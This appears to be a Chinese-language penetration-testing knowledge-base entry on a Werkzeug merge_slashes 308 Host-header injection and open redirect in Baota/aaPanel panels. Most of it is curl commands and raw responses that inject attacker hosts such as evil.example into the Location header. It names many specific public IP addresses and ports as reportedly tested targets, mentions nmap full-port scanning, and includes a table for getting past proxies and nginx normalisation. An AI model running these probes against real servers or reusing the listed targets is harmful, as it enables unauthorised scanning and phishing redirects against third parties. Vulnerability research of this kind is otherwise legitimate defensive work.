# 宝塔/aaPanel（Flask+Werkzeug）Werkzeug merge_slashes 308 → Host 头注入 / 开放重定向

## 原理
Werkzeug 内置 `merge_slashes` 规则：请求路径含 `//` 时返回 308，把路径规范化后重定向。
构造 Location 用的 host 来自 request host（Host 头），未做白名单校验；实测宝塔 HTTP/8888 上
`X-Forwarded-Host` 不被采信，注入源就是**原始 Host 头**；空 Host 时退化为 `http:///a/b`，
说明没有任何配置兜底。
308 发生在 routing 阶段，早于宝塔安全入口（admin_path）的 before_request 校验，所以安全入口开着也照样触发。

## 前置条件
- 目标是 Flask/Werkzeug 驱动的面板（宝塔/aaPanel 8.x+），端口形态包括 8888 明文、自定义 21359/22526/29594/31750 明文、15935/35696 HTTPS 自签。
- 无需认证、无需 Cookie。
- 本机有 fake-ip/企业代理时必须 `--noproxy '*'` 直连。

## 复现（curl，实测可用）

### 0) 指纹基线
```bash
curl -sk --noproxy '*' -D - https://TARGET:PORT/ -o /dev/null   # HTTPS 端口
curl -s  --noproxy '*' -D - http://TARGET:PORT/  -o /dev/null   # 明文端口（8888 / 21359 / 22526 / 29594 / 31750）
# HTTP/1.1 404
# Content-Length: 146
# Server: nginx
# Set-Cookie: <32hex>=; Expires=Thu, 01 Jan 1970 00:00:00 GMT
#   8888 族多为 <32hex>_ssl；35696 族亦为 <32hex>_ssl
#   29594 族为纯 <32hex>（实测 2a29c3400b91e0001bcabd816db8b396）
#   21359 族为纯 <32hex>（实测 0739be1a19e7004c32fd284769c13af1）
#   31750 族为纯 <32hex>（实测 1b5be8437b0337c970368e51e2beab0d）
```
复核 `/login` `/admin` `/pma` `/static/` `/favicon.ico` 同为 404/146 → 面板安全入口启用。

### 1) 基线：// 触发 308（Location 主机=真实 Host）
```bash
curl -sk --noproxy '*' -D - "https://TARGET:PORT/a//b"
```
```http
HTTP/1.1 308 PERMANENT REDIRECT
Content-Type: text/html; charset=utf-8
Content-Length: 249
Location: https://TARGET:PORT/a/b
Server: nginx
X-Frame-Options: SAMEORIGIN
```
```html
<!doctype html>
<html lang=en>
<title>Redirecting...</title>
<h1>Redirecting...</h1>
<p>You should be redirected automatically to the target URL: <a href="https://TARGET:PORT/a/b">https://TARGET:PORT/a/b</a>. If not, click the link.
```

### 2) 注入 Host 头 → Location 变验证者域名（成立）
```bash
curl -sk --noproxy '*' -H "Host: evil.example" -D - "https://TARGET:PORT/a//b"
```
```http
HTTP/1.1 308 PERMANENT REDIRECT
Content-Length: 235
Location: https://evil.example/a/b
```
```html
<p>You should be redirected automatically to the target URL: <a href="https://evil.example/a/b">https://evil.example/a/b</a>. ...
```

### 3) 空 Host 边界（29594 / 31750 实例实测）：Location 退化为 `http:///a/b`
```bash
curl -sk --noproxy '*' -H 'Host;' -D - "http://TARGET:29594/a//b"
```
```http
HTTP/1.1 308 PERMANENT REDIRECT
Content-Length: 209
Location: http:///a/b
```
→ host 段完全来自请求头、无配置兜底，是最干净的「Host 头被直接拼进 Location」证据。
（注：某次材料标题写作「空 Host 暴露内部主机名」，但所给回显中只有 308 与 Set-Cookie，未见主机名回显；31750 实例实测同样只有 `http:///a/b`，该说法未采信、待补证。）

### 4) URL 编码 // 同样触发（绕过简单关键字过滤）
```bash
curl -sk --noproxy '*' -H "Host: attacker.tld" -D - "https://TARGET:PORT/%2f%2fa%2f%2fb"
# Location: https://attacker.tld/a/b
```

### 5) HTTP 明文变体（宝塔面板常见暴露面）
```bash
curl -s --noproxy '*' -D - "http://IP:8888/a//b"
# HTTP/1.1 308 PERMANENT REDIRECT
# Location: http://IP:8888/a/b
# body: <title>Redirecting...</title>

curl -s --noproxy '*' -H "Host: evil.example" -D - "http://IP:8888/a//b"
# HTTP/1.1 308 PERMANENT REDIRECT
# Location: http://evil.example/a/b
# Content-Length: 235
# body: <a href="http://evil.example/a/b">
```
2026-11-09 对以下 8 台 8888 端口逐个实测，8/8 全部成立：
`154.199.200.70`、`154.199.201.85`、`154.199.202.70`、`154.199.203.90`、
`154.199.204.70`、`154.199.205.70`、`154.199.206.85`、`154.199.207.70`
（同族网段按 /24 各抽 1 台，说明是批量同镜像部署，非单点配置问题。）

### 5.1) 29594 端口族（第 5 套独立实例，2026-11-09 实测）
```bash
# 基线：伪 404 146B，cookie 前缀 2a29c340…（与 8888 八台、35696 六台均不同 → 独立实例）
curl -s --noproxy '*' -D - "http://154.199.207.195:29594/"
# HTTP/1.1 404 Not Found / Content-Length: 146 / Server: nginx
# Set-Cookie: 2a29c3400b91e0001bcabd816db8b396=; Expires=Thu, 01 Jan 1970 00:00:00 GMT; Max-Age=0; Path=/

# 注入 Host：Location 直接变验证者域名（无端口，因为 Host 本身没带端口）
curl -s --noproxy '*' -D - -H 'Host: evil.example' "http://154.199.207.195:29594/a//b"
# HTTP/1.1 308 PERMANENT REDIRECT / Content-Length: 233
# Location: http://evil.example/a/b / Server: nginx / X-Frame-Options: SAMEORIGIN

# 空 Host：退化为 http:///a/b
curl -s --noproxy '*' -D - -H 'Host;' "http://154.199.207.195:29594/a//b"
# HTTP/1.1 308 PERMANENT REDIRECT / Content-Length: 209 / Location: http:///a/b

# 同族归因旁证：入口外唯一路由 /close 与 aaPanel 一致
curl -s --noproxy '*' -D - "http://154.199.207.195:29594/close"
# HTTP/1.1 302 FOUND / Content-Length: 189 / Location: / / Server: nginx
```
同行为在 `154.199.200.200:29594` 复现（同一实例，整带同一部署）。

### 5.2) 21359 端口族（第 6 套独立实例，2026-11-09 11:04 HKT 实测）
```bash
# 基线：伪 404 146B，cookie 前缀 0739be1a…（与前述五套均不同 → 第 6 套独立实例）
curl -s --noproxy '*' -D - "http://156.244.74.215:21359/"
# HTTP/1.1 404 Not Found / Content-Length: 146 / Server: nginx

# 注入 Host：308 Location 直接变验证者域名；顺带下发会话 cookie（该实例特征）
curl -s --noproxy '*' --http1.1 -D - -H 'Host: evil.example' "http://156.244.74.215:21359/a//b"
# HTTP/1.1 308 PERMANENT REDIRECT / Content-Length: 233
# Location: http://evil.example/a/b / Server: nginx / X-Frame-Options: SAMEORIGIN
# Set-Cookie: 0739be1a19e7004c32fd284769c13af1=<REDACTED>; HttpOnly; Path=/

# 同族归因旁证
curl -s --noproxy '*' -D - "http://156.244.74.215:21359/close"
# HTTP/1.1 302 FOUND / Location: / / X-Frame-Options: SAMEORIGIN
```
同行为在 `156.244.75.24:21359` 复现（同一实例，同 cookie 前缀）。
该实例的 21359 端口由 nmap -sS -p- 全端口扫描发现，属「安全入口启用 + 自定义端口」的又一部署面；
同样**不能**借此访问面板或绕过安全入口。

### 5.3) 31750 端口族（第 7 套独立实例，2026-11-09 15:32 UTC+8 实测）
```bash
# 基线：伪 404 146B，cookie 前缀 1b5be8437b0337c970368e51e2beab0d（与前述六套均不同 → 第 7 套独立实例）
curl -s --noproxy '*' --http1.1 -D - "http://156.253.43.109:31750/"
# HTTP/1.1 404 Not Found / Content-Length: 146 / Server: nginx
# Set-Cookie: 1b5be8437b0337c970368e51e2beab0d=; Expires=Thu, 01 Jan 1970 00:00:00 GMT; Max-Age=0; Path=/

# 注入 Host：Location 主机段完全取自未校验 Host 头
curl -s --noproxy '*' --http1.1 -D - -H 'Host: evil.example' "http://156.253.43.109:31750/a//b"
# HTTP/1.1 308 PERMANENT REDIRECT / Content-Length: 233
# Location: http://evil.example/a/b / Server: nginx / X-Frame-Options: SAMEORIGIN

# 空 Host：退化为 http:///a/b，本实例不泄露内部主机名
curl -s --noproxy '*' --http1.1 -D - -H 'Host;' "http://156.253.43.109:31750/a//b"
# HTTP/1.1 308 PERMANENT REDIRECT / Content-Length: 209 / Location: http:///a/b

# 同族归因旁证
curl -s --noproxy '*' --http1.1 -D - "http://156.253.43.109:31750/close"
# HTTP/1.1 302 FOUND / Location: /（aaPanel 同族特征）

# 安全入口启用对照：均 404/146，无真登录页
# /login /static/ /favicon.ico /randomxyz123 → 404 Not Found / 146
```
同批次旁证：`nc` / `ssh-keyscan` 判出同 IP 的 7284 端口为 OpenSSH 9.9（与面板本身无关）。
结论同前：可用作开放重定向/Host 头注入，**不提供面板访问、不能绕过安全入口、无可缓存投毒面**，定级 low。

### 5.4) 35696 端口族第 8 套（finding#691，2026-11-09 17:43 HKT 实测）
```bash
# 基线：伪 404 146B + _ssl 清除 cookie；证书/ cookie 前缀与 154.199.202.4:35696 逐字节相同 → 同镜像
curl -sk --noproxy '*' -D - "https://45.197.36.43:35696/" -o /dev/null
# HTTP/1.1 404 Not Found / Content-Length: 146 / Server: nginx
# Set-Cookie: <32hex>_ssl=; Max-Age=0; Path=/
# /login → 404/146（安全入口启用）

# TLS 证书指纹（判同镜像）：serial=94696893
# sha256=E0:49:BE:8C:DA:AE:AB:38:94:02:11:D5:E4:8B:C7:57:4C:C5:EA:DB:53:9F:A1:09:7E:D7:AE:53:01:E9:50:47

# 注入 Host：Location 的 scheme+host 全取自 Host 头，可重定向到任意外域
curl -sk --noproxy '*' -H 'Host: evil.example' -D - "https://45.197.36.43:35696/a//b"
# HTTP/1.1 308 PERMANENT REDIRECT / Content-Length: 235
# Location: https://evil.example/a/b / Server: nginx / X-Frame-Options: SAMEORIGIN
```
结论同前：可构造以真实面板 IP 为起点的可信跳转（钓鱼/品牌滥用），不提供面板访问、不绕安全入口、
无缓存投毒面，定级 low。

### 5.5) 15935 端口族（第 9 套独立实例，task#34 / finding#915，2026-11-19 21:12 UTC 实测）
```bash
# 基线：// 触发 308，Location 回真实 Host（HTTPS 端口，端口号一并出现在 Location 里）
curl -sk --noproxy '*' -D - 'https://52.128.231.203:15935/a//b'
# HTTP/1.1 308 PERMANENT REDIRECT
# Location: https://52.128.231.203:15935/a/b
# Server: nginx / X-Frame-Options: SAMEORIGIN

# 注入 Host：Location 的 host 段完全取自未校验的 Host 头（无同源/白名单校验）
curl -sk --noproxy '*' -D - -H 'Host: evil23445.example' 'https://52.128.231.203:15935/a//b'
# HTTP/1.1 308 PERMANENT REDIRECT
# Location: https://evil23445.example/a/b
# Server: nginx / X-Frame-Options: SAMEORIGIN

# 同族归因旁证：入口外唯一路由 /close → 302 Location: /（aaPanel 特征，确认同栈）
curl -sk --noproxy '*' -D - 'https://52.128.231.203:15935/close'
# HTTP/1.1 302 FOUND / Location: / / X-Frame-Options: SAMEORIGIN
```
注意：该 HTTPS 实例的 308 体不带 Set-Cookie，且 Location 会带上 `:15935` 端口（Host 里带了端口），
这是正常反射而非失败；判断仍只看「Location 的 scheme+host 随 Host 头变化」。
与 15935 同主机同批还发现 OpenSSH 9.6p1（10313）与 ThinkPHP 5.1.39 调试异常页应用（8895），
二者与面板本身无关，另派意图跟进，**不要混进本条结论**。
结论同前：可构造以面板 IP:15935 为起点的可信跳转，不提供面板访问、不绕安全入口、无缓存投毒面，定级 low。

### 5.6) 15935 族姊妹机 52.128.231.202:15935（第 10 套独立实例，task#34 / finding#917，2026-11-19 21:35Z 实测）
```bash
# 0) 基线：安全入口门控生效，根路径为 404/146B
curl -sk --noproxy '*' -D - 'https://52.128.231.202:15935/'
# HTTP/1.1 404 Not Found / Content-Length: 146 / Server: nginx

# 1) 注入 Host：Werkzeug routing 阶段 308，Location 的 scheme+host 全取自未校验 Host 头
curl -sk --noproxy '*' -D - -H 'Host: evil23570.example' 'https://52.128.231.202:15935/a//b'
# HTTP/1.1 308 PERMANENT REDIRECT / Content-Length: 245
# Location: https://evil23570.example/a/b

# 2) 同栈归因旁证：/close → 302 Location: /（aaPanel 特征）
curl -sk --noproxy '*' -D - 'https://52.128.231.202:15935/close'
# HTTP/1.1 302 FOUND / Location: /

# 3) 同镜像判定：与 .203:15935 证书完全一致（Let's Encrypt）
#    serial=050E445C63335C88CF426D5DAF80625655EE
#    sha256=74:4E:93:B1:C3:D0:A6:C9:28:91:BD:2A:43:18:67:76:DF:A7:0D:86:5B:5E:10:46:7C:88:3A:A9:3E:39:FE:E1
#    SAN IP=52.128.231.202  → 同一模板批量部署，姊妹机同缺陷
```
判据与失败排查同 `## 判据` / `## 失败原因排查`：只要 308 且 Location 的 host 随 Host 头变成
`evil23570.example` 即成立；不绕安全入口、不提供面板访问、只读 GET 未写数据，定级 low。

### 5.7) 22526 端口族（第 11 套独立实例，task#34 / finding#922，2026-11-20 00:47 UTC 实测）
```bash
# 0) 基线：nginx 前置直接回默认 404（146B），正常路径到不了 Flask
curl -s --noproxy '*' -D - http://112.121.166.58:22526/
# HTTP/1.1 404 Not Found / Content-Length: 146 / Server: nginx

# 1) 含内部 // 的路径被代理到 Flask/Werkzeug，触发 merge-slash 308，Location 回真实 Host
curl -s --noproxy '*' --path-as-is -D - 'http://112.121.166.58:22526/x//y'
# HTTP/1.1 308 PERMANENT REDIRECT / Content-Length: 249
# Location: http://112.121.166.58:22526/x/y
# body: Werkzeug「Redirecting...」模板

# 2) 注入：Location 的 host 段完全取自未校验 Host 头 → 开放重定向成立
curl -s --noproxy '*' --path-as-is -H 'Host: evil24032.example' -D - 'http://112.121.166.58:22526/x//y'
# HTTP/1.1 308 PERMANENT REDIRECT / Content-Length: 243
# Location: http://evil24032.example/x/y
# X-Frame-Options: SAMEORIGIN
```
对照：同 URL 不带 Host 覆盖 → `Location: http://112.121.166.58:22526/x/y`；
三种 Host 得到三种 Location，证伪条件（Location 不随 Host 变化 / 返回非 308）均未触发。
姊妹机 `112.121.166.59:22526` 为同镜像同门面（`GET /` 404/146B、body md5=8eec510e，见 kb#39844），
同样只能拿到 `/close` 302 与 `//` 308 两处应用层触达，**不提供面板/登录访问、不绕安全入口**。
结论同前：匿名即可让该端口生成指向任意外域的可信跳转，属低危开放重定向 / Host 头注入，定级 low。

### 6) 反向对照：X-Forwarded-Host 不被采信（仅 Host 生效）
```http
GET /a//b HTTP/1.1
Host: 154.199.200.70:8888
X-Forwarded-Host: xfh.example
```
```http
HTTP/1.1 308 PERMANENT REDIRECT
Location: http://154.199.200.70:8888/a/b
```
→ Location 未变。证明注入源是原始 Host；同时说明「换 X-Forwarded-Host 试」在宝塔上是无效排查方向。

### 7) 同镜像 origin 批量确认
同 C 段内其它面板端口重复步骤 1/2，Location 主机随 Host 变化即同族同缺陷。
（HTTPS 35696 侧：154.199.202.4 / 154.199.200.11 / .200.8 / .200.10 / .203.6 / .205.10 / 45.197.36.43 全部成立，
TLS 证书 serial=94696893、issuer=宝塔面板，可作文档内判同镜像的旁证。
HTTPS 15935 侧：52.128.231.203 与 .202 证书 serial/sha256 完全相同，同镜像批量部署。
HTTP 22526 侧：112.121.166.58 与 .59 门面 404/146B、body md5=8eec510e 相同，同镜像批量部署。）

## 判据（三条同时成立）
1. 状态码 308 PERMANENT REDIRECT（不是 301/302/404）；
2. `Location` 的 scheme+host 随 `Host` 头改变（scheme 随请求走：明文即 http，HTTPS 即 https）；
3. 响应体是 Werkzeug 的 `Redirecting...` 页，`<a href>` 同步反射注入主机。

## 失败原因排查
| 现象 | 原因 / 处理 |
|---|---|
| 200 或 301 | nginx 层先做了 rewrite/merge，请求没到 app；加 `--path-as-is`、改用 `%2f%2f` |
| 404/146B | 不是 Flask 面板，或被 WAF 拦；先跑步骤 0 确认指纹 |
| 响应像代理页/自签错 | 走了本地代理 → `--noproxy '*'` |
| 308 但 Location 不随 Host 变 | 前置反代重写了 Host（如 proxy_set_header Host $host）；注意 XFH 不生效，别在这条路上浪费 |
| 空 Host 报 400 | 前置 nginx default_server 兜底了空 Host；以带值 Host 的结果为准 |
| 想借此进面板 | 不可能：// 只做路径合并，合并后仍走安全入口校验（见 kb#840 阴性结论） |

## 影响与定级
- 开放重定向 / Host 头注入：诱导用户经验证者域名访问、钓鱼可信度提升；若前置缓存层不把 Host 计入缓存键，可做 308 响应缓存投毒。
- 不提供任何认证绕过或代码执行，定级 low / info。

## 关联
- kb#840「宝塔/aaPanel 安全入口启用时的判死」（negative）：同一 // 通道，但那篇结论是「绕不过 admin_path」，本条是该通道唯一确认的正向副作用。
- kb#39844「同镜像 aaPanel 安全入口在 112.121.166.59:22526 与 148.66.9.58:22533」（negative）：姊妹机上 // 也只到 308，不能绕入口。
- 本条覆盖十一套暴露面：HTTPS 自定义端口（35696，finding#481 及第 8 台 45.197.36.43，finding#691）、HTTP 8888（finding#496）、HTTP 29594（finding#571，第 5 套独立实例）、HTTP 21359（finding#577，第 6 套独立实例）、HTTP 31750（finding#654，第 7 套独立实例，156.253.43.109）、HTTPS 15935（task#34 / finding#915，第 9 套，52.128.231.203；task#34 / finding#917，第 10 套姊妹机，52.128.231.202）、HTTP 22526（task#34 / finding#922，第 11 套，112.121.166.58）。